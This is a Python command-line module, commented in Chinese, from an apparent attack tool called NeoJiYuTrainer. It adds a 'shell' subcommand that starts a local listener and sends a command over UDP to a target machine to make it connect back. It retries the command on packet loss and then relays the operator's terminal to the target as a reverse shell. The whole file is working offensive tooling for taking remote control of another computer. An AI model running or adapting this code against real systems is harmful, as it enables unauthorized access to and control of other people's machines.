# SPDX-License-Identifier: MIT
"""交互终端的命令行参数与标准输入输出适配。"""

import sys
from queue import Empty, Queue
from threading import Thread
from time import sleep

from NeoJiYuTrainer.Features.Send.Cli import add_port, add_target
from NeoJiYuTrainer.Features.Shell.Service import ShellServer, send_command
from NeoJiYuTrainer.Shared.Logs import Cli as cli_log
from NeoJiYuTrainer.System.Net.Targets import get_ip


def register(commands, defaults):
    """注册功能子命令并沿用统一参数默认值。

    目标与 UDP 端口沿用重放攻击分组的共用参数；本机地址与监听端口由程序
    自动选择，不再提供单独开关。
    """
    shell = commands.add_parser(
        "shell",
        help="反弹终端：本机监听并让目标连回来",
        description="在本机随机空闲端口监听，通过远程命令让目标连回来，"
        "再把当前终端接到这条会话上。本机地址按目标地址自动挑选。",
    )
    shell.set_defaults(**dict(defaults))
    add_target(shell)
    add_port(shell)
    shell.add_argument(
        "--keep-listening",
        action="store_true",
        help="目标断开后继续监听并等待再次连回，Ctrl+C 结束",
    )
    shell.add_argument(
        "--retry-command",
        type=int,
        default=1,
        metavar="COUNT",
        help="连接命令最多下发几次（UDP 丢包时重试），默认 1",
    )
    shell.add_argument(
        "--retry-interval",
        type=float,
        default=2.0,
        metavar="SECONDS",
        help="两次下发连接命令之间的等待秒数，默认 2",
    )
    shell.set_defaults(shell=True)


def run_shell(arguments):
    """启动反弹终端：本机监听、下发连接命令，并把本机终端接到会话上。"""
    log = cli_log.LOG
    if not 1 <= int(arguments.p) <= 65535:
        print("[-] 目标端口必须在 1-65535 之间")
        return 1
    hosts = get_ip(arguments.ip)
    if len(hosts) != 1:
        print("[-] 反弹终端一次只能连接一个目标地址")
        return 1
    host = hosts[0]
    server = ShellServer(port=0, local_ip=None, target=host)
    server.start()
    try:
        listen_host = server.callback_host()
        print(
            "本机监听 %s:%d，脚本服务端口 %d"
            % (listen_host, server.port, server.http_port),
            flush=True,
        )
        command = server.command()
        print("向 %s 下发连接命令（%d 个字符）" % (host, len(command)), flush=True)
        attempts = max(1, int(getattr(arguments, "retry_command", 1) or 1))
        interval = max(0.0, float(getattr(arguments, "retry_interval", 2.0) or 0))
        for attempt in range(attempts):
            if getattr(server, "connected", False):
                break
            send_command(
                host,
                command,
                port=arguments.p,
                report=lambda message: cli_log.report(message, "反弹终端"),
            )
            if attempt + 1 < attempts and not getattr(server, "connected", False):
                sleep(interval)
        log.info(
            "反弹终端",
            "反弹终端",
            "目标：%s；监听端口：%d" % (host, server.port),
        )
        try:
            relay_shell(
                server,
                host,
                keep_listening=bool(getattr(arguments, "keep_listening", False)),
            )
        except KeyboardInterrupt:
            print("\n已结束会话", flush=True)
    finally:
        server.close()
        print("已停止监听与脚本服务", flush=True)
    return 0


def relay_shell(server, host, keep_listening=False):
    """把本机终端与目标会话接起来：本机输入发过去，目标输出回显。"""
    if sys.stdin is None:
        print("当前没有可用的标准输入，只显示目标输出；按 Ctrl+C 结束", flush=True)
        _stream_shell(server, keep_listening=keep_listening)
        return
    lines = Queue()
    Thread(target=_read_stdin, args=(lines,), daemon=True).start()
    print("等待 %s 连回，输入 exit 结束会话" % host, flush=True)
    announced = False
    input_closed = False
    while True:
        output = server.poll()
        if output:
            if not announced:
                announced = True
                print("目标已连回，可以直接输入命令：", flush=True)
            sys.stdout.write(output)
            sys.stdout.flush()
        if server.connected and not announced:
            announced = True
            print("目标已连回，可以直接输入命令：", flush=True)
        if announced and not server.connected:
            if keep_listening:
                announced = False
                print("目标已断开，继续等待目标重新连回", flush=True)
                continue
            print("目标已断开", flush=True)
            return
        if input_closed:
            # 输入结束后继续显示目标输出，直到对端断开或用户 Ctrl+C；
            # 管道输入在发完命令后立即 EOF，不应把会话直接结束。
            sleep(0.2)
            continue
        try:
            line = lines.get(timeout=0.2)
        except Empty:
            continue
        if line is None:
            # 输入结束（管道读完或用户按了 Ctrl+Z）：保留会话收完剩余输出。
            input_closed = True
            continue
        text = line.rstrip()
        if text.strip().lower() in {"exit", "quit"}:
            print("结束会话", flush=True)
            return
        if not server.connected:
            print("目标还没连回来，命令未发送：%s" % text, flush=True)
            continue
        server.send(text)


def _read_stdin(lines):
    """把标准输入逐行放进队列，读到结尾时放一个 None 作为结束标记。"""
    stream = sys.stdin
    if stream is None:
        lines.put(None)
        return
    try:
        for line in stream:
            lines.put(line)
    except OSError, ValueError:
        pass
    lines.put(None)


def _stream_shell(server, keep_listening=False):
    """没有标准输入时只回显目标输出，直到连接断开或用户中断。"""
    announced = False
    try:
        while True:
            output = server.poll()
            if output:
                if not announced:
                    announced = True
                    print("目标已连回，正在显示输出：", flush=True)
                sys.stdout.write(output)
                sys.stdout.flush()
            if server.connected and not announced:
                announced = True
                print("目标已连回，正在显示输出：", flush=True)
            elif announced and not server.connected:
                if keep_listening:
                    announced = False
                    print("目标已断开，继续等待目标重新连回", flush=True)
                    continue
                print("目标已断开", flush=True)
                return
            sleep(0.2)
    except KeyboardInterrupt:
        print("已结束会话", flush=True)
